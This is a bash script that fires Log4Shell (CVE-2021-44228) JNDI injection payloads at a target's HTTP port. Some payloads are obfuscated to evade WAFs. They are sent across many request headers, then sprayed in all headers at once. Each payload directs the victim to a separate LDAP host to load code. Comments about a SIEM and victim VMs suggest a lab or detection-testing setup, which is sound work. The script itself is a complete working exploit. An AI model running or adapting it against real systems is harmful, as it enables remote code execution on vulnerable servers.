#!/usr/bin/env bash
# Log4Shell CVE-2021-44228 — targets port 8086
TARGET=${1:-192.0.2.141}
PORT=8086
JNDI_HOST="192.0.2.101"  # SIEM IP (reachable from victim VMs on same subnet)

echo "[Log4Shell] Sending JNDI payloads to $TARGET:$PORT..."

PAYLOADS=(
  "\${jndi:ldap://$JNDI_HOST:1389/exploit}"
  "\${jndi:ldap://$JNDI_HOST:1389/a}"
  "\${j\${::-n}di:ldap://$JNDI_HOST:1389/bypass}"
  "\${jndi:\${lower:l}dap://$JNDI_HOST:1389/obf}"
  "\${\${::-j}\${::-n}\${::-d}\${::-i}:ldap://$JNDI_HOST:1389/waf}"
)

HEADERS=("User-Agent" "X-Api-Version" "X-Forwarded-For" "Referer" "X-Custom-Header" "Accept-Language" "X-Request-Id" "X-Real-IP" "CF-Connecting-IP" "X-Originating-IP")

for payload in "${PAYLOADS[@]}"; do
  for header in "${HEADERS[@]}"; do
    if [ "$header" = "X-Api-Version" ]; then
      curl -s -o /dev/null -w "[Log4Shell] $header → %{http_code}\n" --max-time 5 \
        -H "$header: $payload" \
        "http://$TARGET:$PORT/"
    else
      curl -s -o /dev/null -w "[Log4Shell] $header → %{http_code}\n" --max-time 5 \
        -H "$header: $payload" \
        -H "X-Api-Version: 1.0" \
        "http://$TARGET:$PORT/"
    fi
    sleep 0.2
  done
done

# Header spray — all at once (matches log4shell-header-spray strategy)
for payload in "${PAYLOADS[@]:0:2}"; do
  curl -s -o /dev/null -w "[Log4Shell-spray] → %{http_code}\n" --max-time 10 \
    -H "User-Agent: $payload" \
    -H "X-Api-Version: $payload" \
    -H "X-Forwarded-For: $payload" \
    -H "Referer: $payload" \
    -H "X-Custom-Header: $payload" \
    -H "Accept-Language: $payload" \
    -H "X-Request-Id: $payload" \
    -H "X-Real-IP: $payload" \
    -H "CF-Connecting-IP: $payload" \
    -H "X-Originating-IP: $payload" \
    "http://$TARGET:$PORT/"
  sleep 0.5
done

echo "[Log4Shell] Complete"
